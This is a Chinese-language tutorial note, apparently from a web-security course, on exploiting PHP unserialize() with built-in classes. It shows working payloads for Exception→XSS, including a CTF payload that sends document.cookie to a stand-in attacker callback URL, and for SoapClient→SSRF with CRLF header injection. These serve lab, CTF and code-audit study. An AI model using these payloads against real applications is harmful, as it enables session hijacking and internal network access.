---
tags: [网络安全, WEB攻防, 小迪网课漏洞学习, 反序列化漏洞]
---

# PHP 反序列化利用进阶：原生类（Exception / SoapClient / SimpleXMLElement）

> [!info] 🧭 知识导航
> 上级：[[MOC - 小迪网课漏洞学习]] ｜ 首页：[[🏠 知识库首页]]
> 上一篇：[[00_PHP反序列化漏洞-原理与利用全集]] ｜ 下一篇：[[02_PHP反序列化漏洞-原理与利用全集]]
> 🔗 相关：[[00_PHP反序列化漏洞-原理与利用全集]] · [[PHP类基础与魔术方法-零基础讲透]] · [[反序列化(Deserialization)漏洞与攻防]] · [[02_PHP反序列化漏洞-原理与利用全集]] · [[PHP反序列化-属性可见性与字符逃逸]] · [[03_PHP反序列化-Phar反序列化与框架利用工具]]

> 一句话总结：当目标项目里**找不到一条现成的 POP 链**时，PHP 自带的一批内置类（`Exception`、`SoapClient`、`SimpleXMLElement` 等）本身就实现了危险的魔术方法，攻击者不需要目标代码里有任何自定义类，**直接拿 PHP 自带的类拼一个对象就能打**。
> 来源：你贴的课堂笔记（原始参考链接见第 10 节，均为你原笔记自带，我未将其作为本篇信息来源）+ 我本机实测
> 适用前提：仅限授权环境、靶场、CTF。
> **本篇整体定级**：🔴 核心为主——"原生类利用"是反序列化攻击里**没有源码、或代码里没有可用自定义类时的标准后备方案**，是渗透测试里真实会用到的技巧，不是只在 CTF 里出现。

> [!tip] 📊 分级图例
> 🔴 核心 —— 高频通用的吃饭家伙：必须真正理解 + 能复现，反复练
> 🟡 重要 —— 实战会用但不是每天：懂原理，会查会用，不用背
> 🟢 了解 —— 概念值得懂、细节备查：读一遍建立概念，存着备查
> ⚪ 扫过 —— 可遇不可求 / 冷门 / 已过时：知道名字即可，不用花时间

---

## 0. 先看这张地图

上一篇讲的 POP 链，前提是"目标项目里得有能拼起来的自定义类"。但真实渗透测试里，你拿到一个反序列化点时，**往往根本不知道目标项目用了哪些自定义类，更别说去拼链**。这时候就要转向一个事实：**PHP 本身自带了几百个内置类，其中一部分天生就实现了危险的魔术方法，不需要目标项目写任何代码，直接拿来用就行**。

| 知识点 | 分级 | 一句话作用 |
|---|---|---|
| 利用原生类的 3 个前提条件 | 🔴 核心 | 决定了这条路能不能走通 |
| 怎么批量找出当前环境里哪些原生类能用 | 🔴 核心 | 不用死记硬背类名，用脚本扫出来 |
| `Exception` 类 → XSS | 🔴 核心 | 最简单、最常用的一个，必须掌握 |
| `SoapClient` 类 → SSRF | 🔴 核心 | 真实渗透里命中率很高，必须掌握 |
| `SimpleXMLElement` 类 → XXE | 🟡 重要 | 原理要懂，具体 payload 构造有版本坑，用到时查 |
| 真实 CTF 案例讲解 | 🟡 重要 | 练手材料，不用背 payload |

---

## 1. 利用原生类的 3 个前提条件 🔴 核心 —— 必须吃透，动手复现

你原笔记列了 3 条，我逐条讲清楚"为什么是这个条件"：

| 条件 | 为什么必须满足 |
|---|---|
| ① 有触发魔术方法 | 这是第一篇笔记反复强调的——没有自动触发点（`__destruct`/`__wakeup`/`__toString` 等），反序列化出来的对象再怎么控制属性值也不会自动跑代码 |
| ② 魔术方法里有"利用价值" | 光触发还不够，魔术方法里面得真的做了危险操作（发网络请求、拼接命令、输出用户可控内容），不然触发了也白触发 |
| ③ 部分自带类需要对应扩展开启 | `SoapClient` 依赖 `soap` 扩展，`SimpleXMLElement` 依赖 `simplexml`/`xml` 扩展——**我在实测时，默认的 PHP 环境里这两个扩展都没装，装了 `php-soap`、`php-xml` 之后这两个类才能用**。这意味着拿到目标环境后，第一件事是先确认它装了哪些 PHP 扩展（比如通过报错信息、`phpinfo()` 泄露、或者间接试探） |

---

## 2. 怎么批量找出当前环境能用的原生类 🔴 核心 —— 必须吃透，动手复现

你给的这段脚本的作用是：**把 PHP 当前已加载的所有类遍历一遍，挑出谁身上有危险的魔术方法**。逐行讲：

```php
<?php
$classes = get_declared_classes();
// get_declared_classes() 返回"这次脚本运行到目前为止，PHP 已经知道的所有类名"
// 包括语言内置的 + 已加载扩展带来的 + 你自己定义的

foreach ($classes as $class) {
    $methods = get_class_methods($class);
    // get_class_methods() 返回某个类所有"公开可调用"的方法名列表

    foreach ($methods as $method) {
        if (in_array($method, array(
            '__construct','__destruct','__toString','__wakeup','__call',
            '__callStatic','__get','__set','__isset','__unset','__invoke','__set_state'
        ))) {
            // 如果这个方法名恰好是我们关心的某个魔术方法，就打印出来
            print $class . '::' . $method . "\n";
        }
    }
}
```

**我在本机实测跑了这个脚本**（环境：Ubuntu 24.04 容器，PHP 8.3.6，装了 `php-soap`、`php-xml` 扩展），一共扫出 **289 条**命中记录，其中包括：

```
Exception::__construct
Exception::__wakeup
Exception::__toString
...
SimpleXMLElement::__construct
SimpleXMLElement::__toString
...
SoapClient::__construct
SoapClient::__call
```

**这份实测结果和你原笔记要讲的三个案例完全对得上**：`Exception` 暴露了 `__toString`，`SoapClient` 暴露了 `__call`，`SimpleXMLElement` 暴露了 `__construct` —— 这不是巧合，而是这个扫描脚本本来就是用来"主动发现"这类利用点的标准手段。**拿到一个目标的 PHP 环境（比如通过信息泄露确认了 PHP 版本和扩展），完全可以把这个脚本丢进一个本地相同版本的 PHP 环境里跑一遍，得到一份"当前这个目标理论上能用哪些原生类"的清单**，而不是死记硬背几个类名。

---

## 3. 案例 1：`Exception` 类 + `__toString` → XSS 🔴 核心 —— 必须吃透，动手复现

### 3.1 利用链条

```
攻击者构造一个 Exception 对象，把报错信息(message)设成一段 <script> 标签
        ↓
通过 unserialize() 还原成真正的 Exception 对象
        ↓
目标代码后续 echo 了这个对象（或者没加任何处理地输出了它）
        ↓
echo 一个对象会自动触发 __toString（见上一篇第 3.5 节）
        ↓
Exception 自带的 __toString 会把你设置的 message 原样拼进返回的字符串里
        ↓
这段 <script> 标签原样出现在 HTTP 响应里，浏览器当真脚本执行 → XSS
```

### 3.2 完整链条代码（攻击者 + 服务端一体，已实测）

下面这份代码把 3.1 的每一步都对应到了具体代码行上，**攻击者一侧**和**服务端一侧**写在同一个文件里，方便你对着链条逐行看：

```php
<?php
// ========== 案例1完整链条：Exception + __toString -> XSS ==========

// ----- 链条第①步：攻击者一侧，离线构造 payload -----
// 攻击者构造一个 Exception 对象，把报错信息(message)设成一段 <script> 标签
$evil = new Exception("<script>alert('xiaodi')</script>");
$payload = urlencode(serialize($evil));
echo "[攻击者] 构造好的 payload（会作为 GET 参数发给服务器）:\n$payload\n\n";

// ----- 链条第②③步：服务端一侧（模拟一个有漏洞的接口）-----
echo "=== 以下模拟服务端代码：unserialize(\$_GET['code']); echo \$a; ===\n";
function vulnerable_endpoint($raw_get_param) {
    // 第②步：通过 unserialize() 还原成真正的 Exception 对象
    $a = unserialize(urldecode($raw_get_param));

    // 第③步：目标代码后续 echo 了这个对象（没做任何过滤）
    echo "[服务端] echo \$a 的输出结果：\n";
    echo $a . "\n";
    // 第④⑤⑥步：echo 一个对象会自动触发 __toString ->
    //          Exception 自带的 __toString 把 message 原样拼进返回字符串 ->
    //          这段 <script> 原样出现在 HTTP 响应里，浏览器当真脚本执行 -> XSS
}
vulnerable_endpoint($payload);
```

**我的实测输出**（环境：PHP 8.3.6）：

```
[攻击者] 构造好的 payload（会作为 GET 参数发给服务器）:
O%3A9%3A%22Exception%22...（省略，完整内容见你自己跑出来的结果）

=== 以下模拟服务端代码：unserialize($_GET['code']); echo $a; ===
[服务端] echo $a 的输出结果：
Exception: <script>alert('xiaodi')</script> in /home/claude/php_test/case1_full_chain.php:6
Stack trace:
#0 {main}
```

**为什么用 `Exception` 而不是自己写类**：目标代码可能根本没有任何一个会 `echo` 出来、同时又让你随便塞字符串的自定义类，但 `Exception` 是 PHP 语言自带的，**任何 PHP 环境都有它**，而且它的构造函数第一个参数就是"自由文本"，天生适合塞 payload。

**两个值得注意的实测细节**（原笔记没提到）：① `echo` 一个 `Exception` 对象，输出的**不只是你设置的 message**，还会带上文件路径、行号、调用栈这些"噪音文字"，但这完全不影响 XSS 生效——浏览器的 HTML 解析器并不关心 `<script>` 标签前后有没有别的文字，只要这段标签完整出现在响应体里就会被当成脚本执行；② `Exception` 的属性大多是 `private`/`protected`，序列化字符串里属性名会带一段不可见的 NUL 字节前缀（比如 `\0*\0message`），这是 PHP 内部对非 `public` 属性的编码规则，和上一篇笔记第 1.3 节讲的"属性名字符串长度"规则完全一致，只是属性名本身变长了（带了隐藏前缀），手写这类 payload 时建议用 `serialize()` 跑出来再改，而不是从零手敲。

### 3.3 看目标代码：什么时候该想到用 `Exception`？

> [!note] 🔎 补充（非原笔记内容，我已逐条实测核实）
> 这一节回答你问的核心问题：**不是看到 `unserialize()` 就立刻想到 `Exception`，而是要看"反序列化结果在后面被怎么用"**。`Exception` 的利用前提是：**这个值后面被当成字符串用了**（不管是直接输出、拼接、还是隐式类型转换），因为只有"当字符串用"才会触发 `__toString`。

**✅ 符合条件的目标代码长这样**——同样给几个带真实业务背景的场景：

```php
<?php
// ------------------------------------------------------------
// 场景①：用户偏好/个性化设置展示页面
// 业务背景：用户的页面布局偏好存在数据库，每次访问个人中心时取出来显示
// ------------------------------------------------------------
class ProfileController {
    public function showPreferences($userId) {
        $row = $this->db->query(
            "SELECT pref_blob FROM user_prefs WHERE user_id = ?", [$userId]
        )->fetch();

        $pref = unserialize($row['pref_blob']);   // 反序列化点

        echo "<div class='welcome-banner'>欢迎回来，您的偏好设置：" . $pref . "</div>";
        // <- 识别信号：字符串拼接，会触发 __toString
    }
}

// ------------------------------------------------------------
// 场景②：操作审计日志记录
// 业务背景：用户的每次关键操作会被封装成一个"操作对象"，
//          从消息队列取出后写进审计日志，方便事后排查
// ------------------------------------------------------------
class AuditLogger {
    public function logUserAction($actionBlob) {
        // 反序列化点：actionBlob 来自消息队列，如果队列本身暴露、没鉴权，攻击者能直接塞数据
        $action = unserialize($actionBlob);

        $this->writeLog("用户执行了操作: " . $action . "\n");
        // <- 识别信号：同样是字符串拼接
    }
}

// ------------------------------------------------------------
// 场景③：短信/邮件通知内容拼装
// 业务背景：根据模板数据对象，拼出要发给用户的通知文案
// ------------------------------------------------------------
class NotificationService {
    public function sendTemplatedSms($userId, $templateDataBlob) {
        $templateData = unserialize($templateDataBlob);   // 反序列化点

        $body = sprintf("尊敬的用户，您的订单状态：%s", $templateData);
        // <- 识别信号：sprintf 的 %s 占位符，会把参数当字符串用，触发 __toString
        $this->smsGateway->send($userId, $body);
    }
}

// ------------------------------------------------------------
// 场景④：缓存版本号校验
// 业务背景：每次读缓存前，先比较缓存里记录的版本号和当前版本是否一致
// ------------------------------------------------------------
class CacheValidator {
    public function isStillValid($cachedBlob, $currentVersion) {
        $cachedVersion = unserialize($cachedBlob);   // 反序列化点

        if ($cachedVersion == $currentVersion) {
            // <- 识别信号：和字符串做 == 宽松比较，同样会触发 __toString
            return true;
        }
        return false;
    }
}
```

**4 个场景的共同点**：`echo`、字符串拼接 `.`、`sprintf` 的 `%s`、宽松比较 `==`——这些写法看起来风格各不相同，但本质都是"把这个变量当字符串用"，背后都会触发 `__toString`。

**换成最简写法，核心模式就是**（我逐条实测过以下写法都会触发 `__toString`）：

```php
<?php
$pref = unserialize($rawData);
echo $pref;                                // 写法①：直接输出
echo "前缀" . $pref;                        // 写法②：字符串拼接
echo "前缀{$pref}";                         // 写法③：字符串插值
$x = (string)$pref;                        // 写法④：强制类型转换
$msg = sprintf("%s", $pref);                // 写法⑤：sprintf 的 %s 占位符
$len = strlen($pref);                       // 写法⑥：传给任何"要求字符串参数"的函数
if ($pref == "something") { /* ... */ }     // 写法⑦：和字符串做 == 宽松比较
```

**我逐条实测验证了以上 7 种写法全部会触发 `__toString`**（环境：PHP 8.3.6），每一种我都单独跑过，输出都能看到 `__toString 被触发了` 这行标记。

**❌ 不符合条件、`Exception` 打不进去的目标代码**：

```php
<?php
$pref = unserialize($_COOKIE['pref']);
var_dump($pref);      // 只是打印对象结构，不会触发 __toString
print_r($pref);       // 同上，只是打印结构
$json = json_encode($pref);   // json_encode 看对象的公开属性，也不走 __toString
```

**我同样实测验证了这 3 种写法都不会触发 `__toString`**——这解释了为什么"看到 `unserialize()`"本身不足以判断能不能用 `Exception`，必须接着往下看这个变量具体被怎么用。

**判断口诀**：**凡是代码里要求"这个变量必须是字符串"的地方，PHP 都会偷偷帮你调一次 `__toString`**；凡是只是"看一眼这个变量的结构/类型"的地方（`var_dump`、`print_r`、`json_encode`、`gettype`），都不会。

### 3.4 `Exception::__toString` 内部逻辑到底是什么

你问"我怎么知道会触发这个魔术方法，这个方法内部逻辑是怎样的"——分两件事回答：

**①"会不会触发"，看的是第 3.3 节讲的调用方式，不是看 `Exception` 类本身**——`Exception` 只是"恰好实现了 `__toString`"，真正决定触发不触发的开关，永远在**目标代码怎么用这个变量**，这是通用规律，换成任何其他带 `__toString` 的类（自定义的或原生的）都一样看这一条。

**②`__toString` 内部到底做了什么**：我用反射工具查了一下：

```
isFinal: bool(false)      // 没有被锁死，子类可以重写（但基类 Exception 本身没有被你修改的机会——
                           // 你能控制的只是 message/file/line 这些属性的值，不是这段逻辑本身）
isInternal: bool(true)    // 这段逻辑是用 C 语言写在 PHP 解释器内部的，不是普通 PHP 代码，
                           // 所以你没法像查自定义类那样直接看到它的 PHP 源码
```

**它是编译进 PHP 内核的 C 代码**，没法像查你自己写的类一样翻开源文件看。但它的行为是公开文档化、而且我已经实测反复验证过的固定格式：

```
{类名}: {message} in {file}:{line}
Stack trace:
{trace_as_string}
```

**逐段讲**：

| 占位符 | 从哪来 | 攻击者能不能控制 |
|---|---|---|
| `{类名}` | 固定写死，就是 `Exception`（或者你反序列化出来的具体子类名） | 能控制成哪个类，但文字本身不能改 |
| `{message}` | 构造函数第一个参数，或者反序列化字符串里 `message` 属性的值 | **能**——这正是塞 `<script>` payload 的地方 |
| `{file}` / `{line}` | `Exception` 对象的 `file`/`line` 私有属性 | **也能**——我用反射直接改过这两个属性再重新 `serialize()`，验证过确实能把这两处清空/归零（见下方实测），但无法去掉"`in :0`"这几个字和"`Stack trace:`"这行本身，因为这是 C 代码里写死的固定文字 |
| `{trace_as_string}` | 调用栈信息，等价于 `$e->getTraceAsString()` | 同样是对象的 `trace` 属性，也能在序列化字符串里直接篡改/清空 |

**我实测验证了"清理噪音"这件事**（环境：PHP 8.3.6）：

```php
<?php
$e = new Exception("<script>alert(1)</script>");
$ref = new ReflectionObject($e);
foreach (['file', 'line'] as $propName) {
    $prop = $ref->getProperty($propName);
    $prop->setAccessible(true);   // file/line 是 private，反射绕过权限直接改
    $prop->setValue($e, $propName === 'line' ? 0 : '');
}
$clean = serialize($e);   // 用改过属性之后的对象重新生成序列化字符串
```

实测输出（`echo` 还原后的对象）：

```
Exception: <script>alert(1)</script> in :0
Stack trace:
#0 {main}
```

**这证明了**：`file`/`line` 这两处噪音确实能清空，但 `"Exception: "` 前缀、`" in :0"`、`"Stack trace:\n#0 {main}"` 这些固定文字去不掉——因为它们不是属性值，是写死在 C 代码里的格式模板。真实攻击里这点噪音完全不影响 `<script>` 标签被浏览器执行，可以不用纠结能不能清理干净。

### 3.5 把 `__toString` 当成"看得懂的 PHP 代码"来理解

你说不关心底层是 C 代码还是 PHP 代码，只想知道**这个魔术方法里的代码逻辑长什么样，好让你知道该往 `Exception` 对象里塞什么数据**——那我直接把它内部的行为，"翻译"成一段等价的、看得懂的 PHP 伪代码（这不是 PHP 官方源码，是我基于上面所有实测结果反推还原出来的"它如果是用 PHP 写的，会长这样"）：

```php
<?php
// 这不是 Exception 类的真实源码（真实实现是 C 代码），
// 而是我根据实测行为反推出的"等价逻辑"，帮你理解该往里面塞什么数据
class Exception等价逻辑示意 {
    private $message;   // 对应 new Exception("这里的内容")
    private $file;
    private $line;
    private $trace = [];

    public function __toString() {
        // 核心就这一行：把几个属性值拼成一个固定格式的字符串返回
        return get_class($this) . ": " . $this->message
             . " in " . $this->file . ":" . $this->line . "\n"
             . "Stack trace:\n" . $this->traceToString();
    }
}
```

**这段伪代码直接回答你的问题"该往 `Exception` 里塞什么数据"**：

| 你想控制的效果 | 对应要塞的数据 | 怎么塞 |
|---|---|---|
| 让输出里包含你的 `<script>` payload | `message` 属性 | 最简单：`new Exception("你的payload")`，构造函数第一个参数就是它；或者拿到序列化字符串后直接改 `message` 字段的值 |
| 想让输出干净一点，去掉文件路径 | `file`、`line` 属性 | 第 3.4 节已实测：用反射把这两个属性设成 `''` 和 `0` 再重新 `serialize()`，或者直接在序列化字符串里把这两段改空 |
| 不想要调用栈信息 | `trace` 属性 | 默认就是空数组（`new Exception()` 自己创建时如果没有真的抛出过，trace 本来就是空的），不用额外处理 |
| 想让输出显示成别的"类名"开头 | 把反序列化的类型从 `Exception` 换成它的某个子类（比如 `Error`、`TypeError`） | 这些类都继承了同样的 `__toString` 逻辑，换一下 `O:9:"Exception"` 这段的类名和长度即可，内部字段结构不变 |

**一句话总结该怎么用**：你不需要理解"PHP 内核怎么实现字符串拼接"，只需要记住**这四个属性（`message`/`file`/`line`/`trace`）就是你能摆弄的全部材料**，`__toString` 做的事情就是"按固定模板把它们拼起来返回"——这就是为什么前面的 payload 里，你只需要改 `message` 这一个字段，其他字段保持 `new Exception()` 默认生成的样子就够用了。

### 3.5 真实 CTF 案例：[BJDCTF 2nd]xss之光

```php
<?php
$poc = new Exception("<script>window.open('http://目标回连地址/?'+document.cookie);</script>");
echo urlencode(serialize($poc));
```

**和基础版的区别**：这里不是弹个 `alert`，而是**把当前用户的 Cookie 发送到攻击者控制的服务器**（经典的"盲打 XSS 带 Cookie"套路），`window.open` 发起的这次请求的 URL 里会带上 `document.cookie` 的内容，攻击者只要在自己服务器上记录访问日志，就能拿到受害者的 Cookie 去做会话劫持。

---

## 4. 案例 2：`SoapClient` 类 + `__call` → SSRF 🔴 核心 —— 必须吃透，动手复现

### 4.1 利用链条

```
攻击者构造一个 SoapClient 对象，location/uri 指向攻击者想让服务器去访问的地址
        ↓
通过 unserialize() 还原成真正的 SoapClient 对象
        ↓
目标代码后续调用了这个对象上"任何一个它本来没有的方法"（比如 $s->a()）
        ↓
调用不存在的方法自动触发 __call（见上一篇第 3.4 节）
        ↓
SoapClient 的 __call 内部实现会去真的发起一次 SOAP/HTTP 请求，地址就是你在 location 里设置的值
        ↓
服务器替攻击者向内网地址发起了请求 → SSRF（服务端请求伪造）
```

### 4.2 完整链条代码（攻击者 + 服务端一体，已实测）

```php
<?php
// ========== 案例2完整链条：SoapClient + __call -> SSRF ==========

// ----- 链条第①步：攻击者一侧，离线构造 payload -----
// location/uri 指向攻击者想让服务器去访问的地址（真实攻击里可以填内网地址，比如云元数据接口）
$evil = new SoapClient(null, array(
    'location' => 'http://127.0.0.1:1/aaa',
    'uri'      => 'http://127.0.0.1:1'
));
$payload = serialize($evil);
echo "[攻击者] 构造好的 payload:\n$payload\n\n";

// ----- 链条第②③④步：服务端一侧（模拟一个有漏洞的接口）-----
echo "=== 以下模拟服务端代码：unserialize(\$_GET['ssrf']); \$s->a(); ===\n";
function vulnerable_endpoint($raw) {
    // 第②步：通过 unserialize() 还原成真正的 SoapClient 对象
    $s = unserialize($raw);

    // 第③步：目标代码调用了这个对象上"本来不存在"的方法 a()
    try {
        $s->a();
        // 第④步：调用不存在的方法自动触发 __call ->
        //        SoapClient 内部真的会发起一次网络请求，地址就是 location 里设置的值 -> SSRF
    } catch (\Throwable $e) {
        echo "[服务端] 尝试连接时报错（这正好证明了服务端真的发起了请求）: " . $e->getMessage() . "\n";
    }
}
vulnerable_endpoint($payload);
```

**我的实测输出**（环境：PHP 8.3.6 + php-soap 扩展）：

```
[攻击者] 构造好的 payload:
O:10:"SoapClient":36:{...（完整字段较长，省略，见你自己跑出来的结果）...}

=== 以下模拟服务端代码：unserialize($_GET['ssrf']); $s->a(); ===
[服务端] 尝试连接时报错（这正好证明了服务端真的发起了请求）: Could not connect to host
```

**这条报错本身就是最好的证明**：PHP **真的尝试去连接**了我故意设成的 `127.0.0.1:1`（一个没人监听的端口），只是因为没有服务在监听才报错。**如果把这个地址换成目标内网里真实存在的服务（比如云服务器的元数据接口 `169.254.169.254`，或者内网管理后台），这次"尝试连接"就会变成一次真正的内网探测/请求**——这正是 SSRF 的核心危害：借助目标服务器的网络位置，访问攻击者自己到不了的内网资源。

### 4.3 看目标代码：什么时候该想到用 `SoapClient`？

> [!note] 🔎 补充（非原笔记内容，我已逐条实测核实）
> `SoapClient` 的利用前提和 `Exception` 不一样：它要求**反序列化结果后面被调用了"某个方法"**——而且**不管调用的方法叫什么名字**，因为 `SoapClient` 根本没实现任何业务方法，随便调哪个都会被 `__call` 接住。

**✅ 符合条件的目标代码长这样**——下面给 4 个贴近真实业务的场景，而不是简化过的单行示例，方便你对着自己审计的代码找感觉：

```php
<?php
// ------------------------------------------------------------
// 场景①：电商后台"移入收藏/稍后购买"功能
// 业务背景：用户点"移入收藏"时，后端把当前购物车对象 serialize() 存进数据库；
//          下次打开"我的收藏"页面时，取出来 unserialize() 恢复购物车状态
// ------------------------------------------------------------
class CartController {
    public function restoreSavedCart($userId) {
        $row = $this->db->query(
            "SELECT cart_snapshot FROM saved_carts WHERE user_id = ?", [$userId]
        )->fetch();

        // 反序列化点：cart_snapshot 这个字段如果写入时没做签名校验，
        // 攻击者只要能通过别的漏洞（比如越权、SQL注入）改到这一行数据，这里就能被打
        $cart = unserialize($row['cart_snapshot']);

        // 业务逻辑：取出购物车后，重新算一遍总价（刷新汇率/优惠券有效期）
        $cart->recalculateTotal();   // <- 识别信号：这里调用了方法，不管 recalculateTotal 具体做什么
        return $this->renderCartView($cart);
    }
}

// ------------------------------------------------------------
// 场景②：支付/事件回调分发系统（类似插件机制）
// 业务背景：系统允许在运营后台配置"某个事件发生后要执行的处理器"，
//          处理器对象被 serialize() 存进配置表，事件触发时取出来执行
// ------------------------------------------------------------
class WebhookDispatcher {
    public function dispatch($eventName, $payload) {
        $handlerConfig = $this->configRepo->get("handler.$eventName");

        // 反序列化点：这个配置通常只有管理员能改，
        // 但如果配置接口本身有未授权访问/越权漏洞，攻击者就能间接写入恶意内容
        $handler = unserialize($handlerConfig);

        $handler->process($payload);   // <- 识别信号
    }
}

// ------------------------------------------------------------
// 场景③：Redis 异步队列 worker（类似简化版的 Laravel Queue）
// 业务背景：前端触发耗时操作（比如生成报表）时，后端把"任务对象"
//          serialize() 后推进 Redis 队列，worker 进程异步取出执行
// ------------------------------------------------------------
class JobWorker {
    public function run() {
        while (true) {
            $raw = $this->redis->blpop('job_queue', 0);

            // 反序列化点：理论上队列里只有系统自己推进去的任务，
            // 但如果 Redis 暴露在公网且没设密码（真实环境里这类配置失误并不少见），
            // 攻击者能直接连上 Redis 往队列里塞数据
            $job = unserialize($raw[1]);

            $job->handle();   // <- 识别信号
        }
    }
}

// ------------------------------------------------------------
// 场景④：后台"导入历史报表快照"功能
// 业务背景：管理员可以上传一个 .dat 备份文件，恢复之前导出的报表对象状态
// ------------------------------------------------------------
class ReportImporter {
    public function importFromFile($uploadedFilePath) {
        // 反序列化点：文件内容完全由上传者决定，是最直接的用户可控输入
        $report = unserialize(file_get_contents($uploadedFilePath));

        $report->save();   // <- 识别信号
    }
}
```

**4 个场景的共同点**：不管方法叫 `recalculateTotal()`、`process()`、`handle()` 还是 `save()`，**具体叫什么名字完全不重要**，重要的只是"反序列化出来的变量后面跟了一个 `->方法名()`"这个动作本身存在。你拿到真实代码审计时，看到 `unserialize(...)` 之后，顺着这个变量往下扫，只要能找到任何一处方法调用，就值得往 `SoapClient` 这条路试。

**换成最简写法，核心模式就是**（我逐条实测过以下写法都会触发 `__call`）：

```php
<?php
$task = unserialize($rawData);
$task->xxx();                          // 写法①：直接调用某个方法（随便叫什么名字都行）
$m = "xxx"; $task->$m();               // 写法②：方法名是变量，动态调用
call_user_func([$task, "xxx"]);        // 写法③：用 call_user_func 调用
is_callable([$task, "xxx"]) && $task->xxx();  // 写法④：先用 is_callable 守卫，再调用——依然会被触发！
```

**我逐条实测验证了以上 4 种写法全部会触发 `__call`**（环境：PHP 8.3.6 + php-soap 扩展）。

**❌ 不符合条件、会被挡住的目标代码**：

```php
<?php
$task = unserialize($_POST['task']);
if (method_exists($task, "run")) {    // 用 method_exists 守卫
    $task->run();
}
```

**我实测验证了这一种会被完全挡住**：`method_exists()` 检查的是"这个类有没有真的声明过这个方法"，`SoapClient` 确实没声明 `run()` 这个方法，所以 `method_exists()` 老老实实返回 `false`，后面的调用根本不会执行——**`__call` 不会让 `method_exists()` 产生错觉**。

**一个容易搞混、但我已实测分清楚的关键区别**：`method_exists()` 会挡住攻击，但**长得很像的 `is_callable()` 不会**——这是因为 `is_callable()` 在底层检查时，会考虑"这个类有没有实现 `__call`"，只要实现了 `__call`，`is_callable()` 就认为"这个调用是合法的"，返回 `true`。**代码审计时如果看到用 `is_callable()` 做权限/合法性检查，不要误以为它和 `method_exists()` 一样安全。**

**判断口诀**：**反序列化结果后面只要出现"对象 + 箭头 + 方法调用"这个动作（不管写法变不变），都值得试 `SoapClient`；如果调用前有 `method_exists()` 守卫，这条路大概率走不通；如果只有 `is_callable()` 守卫，这条路依然能走通。**

### 4.3.1 把 `__call` 当成"看得懂的 PHP 代码"来理解（已用抓包验证，不是猜的）

同样，你关心的是"这个魔术方法里的代码逻辑长什么样，好让我知道该往 `SoapClient` 对象里塞什么数据"。这次我没有停留在猜测，而是**真的在本机起了一个记录原始请求内容的小型 HTTP 服务器，让 `SoapClient` 真的把请求发过去，抓包看它到底发了什么**：

```php
<?php
// 实测用的代码：location 指向我本地起的抓包服务器
$client = new SoapClient(null, array(
    'location' => 'http://127.0.0.1:8899/',
    'uri'      => 'http://attacker-controlled-namespace/'
));
$client->myCustomMethodName("参数1的值", 123);   // 调用一个根本不存在的方法，触发 __call
```

**抓到的真实原始 HTTP 请求**（一个字都没改，原样贴出来）：

```
METHOD: POST
URI: /
HEADER HTTP_USER_AGENT: PHP-SOAP/8.3.6
HEADER HTTP_CONTENT_TYPE: text/xml; charset=utf-8
HEADER HTTP_SOAPACTION: "http://attacker-controlled-namespace/#myCustomMethodName"
BODY:
<?xml version="1.0" encoding="UTF-8"?>
<SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/" xmlns:ns1="http://attacker-controlled-namespace/" ...>
<SOAP-ENV:Body>
  <ns1:myCustomMethodName>
    <param0 xsi:type="xsd:string">参数1的值</param0>
    <param1 xsi:type="xsd:int">123</param1>
  </ns1:myCustomMethodName>
</SOAP-ENV:Body>
</SOAP-ENV:Envelope>
```

**把这份真实抓包结果"翻译"成等价伪代码**：

```php
<?php
// 同样不是真实源码，是我根据抓包结果反推出的等价逻辑
class SoapClient等价逻辑示意 {
    private $location;   // 构造函数里的 'location' 配置项
    private $uri;        // 构造函数里的 'uri' 配置项

    public function __call($methodName, $arguments) {
        // 核心逻辑：拿 $methodName（你调用的方法名）和 $arguments（你传的参数）
        // 拼成一份 SOAP 协议规定格式的 XML，POST 发到 $this->location 这个地址
        $xmlBody = $this->buildSoapEnvelope($methodName, $arguments, $this->uri);
        return $this->sendHttpPost($this->location, $xmlBody, [
            'Content-Type' => 'text/xml; charset=utf-8',
            'SOAPAction'   => $this->uri . '#' . $methodName,
        ]);
    }
}
```

**这段伪代码 + 抓包结果直接回答你的问题"该往 `SoapClient` 里塞什么数据"**：

| 你想控制的效果 | 对应要塞的数据 | 证据（对照抓包结果） |
|---|---|---|
| 决定这次伪造的请求**最终发到哪里**（SSRF 打的目标） | 构造函数里的 `location` 选项 | 抓包里 `URI`/服务器收到请求的地址，就是你填的 `http://127.0.0.1:8899/` |
| 决定 XML 里的命名空间、`SOAPAction` 请求头长什么样 | 构造函数里的 `uri` 选项 | 抓包里 `xmlns:ns1="http://attacker-controlled-namespace/"` 和 `SOAPAction` 头，原样用了你填的 `uri` 值 |
| 决定请求体里"调了哪个方法"这个字段 | **目标代码调用的方法名**（不是你在 `SoapClient` 对象里填的数据，而是目标代码本身写了 `$obj->xxx()`） | 抓包里 `<ns1:myCustomMethodName>` 这个标签名，和 `SOAPAction` 里的 `#myCustomMethodName`，都原样用了我调用时写的方法名 |
| 决定请求体里带了什么"参数" | **目标代码调用方法时传的参数**（同样不是你在对象里填的） | 抓包里 `<param0>`/`<param1>`，对应我调用时传的 `"参数1的值"` 和 `123` |

**一句话总结该怎么用**：`location` 和 `uri` 是你在构造 `SoapClient` 对象（也就是写 payload）时就能定死的两个关键字段，`location` 决定了"打到哪"，这是做 SSRF 时你唯一需要精心设置的东西；至于请求里具体调了什么方法、带了什么参数，那是**目标代码自己的写法决定的，不是你控制的**——这也解释了为什么第 4.3 节说"不管调用的方法叫什么名字都行"：因为对 SSRF 的效果来说，根本不重要，重要的只是"确实发起了一次到 `location` 的请求"这件事本身。

### 4.4 真实 CTF 案例：CTFSHOW-259

```php
<?php
$ua = "aaa\r\nX-Forwarded-For:127.0.0.1,127.0.0.1\r\nContent-Type:application/x-www-form-urlencoded\r\nContent-Length:13\r\n\r\ntoken=ctfshow";
$client = new SoapClient(null, array(
    'uri'        => 'http://127.0.0.1/',
    'location'   => 'http://127.0.0.1/flag.php',
    'user_agent' => $ua
));
echo urlencode(serialize($client));
```

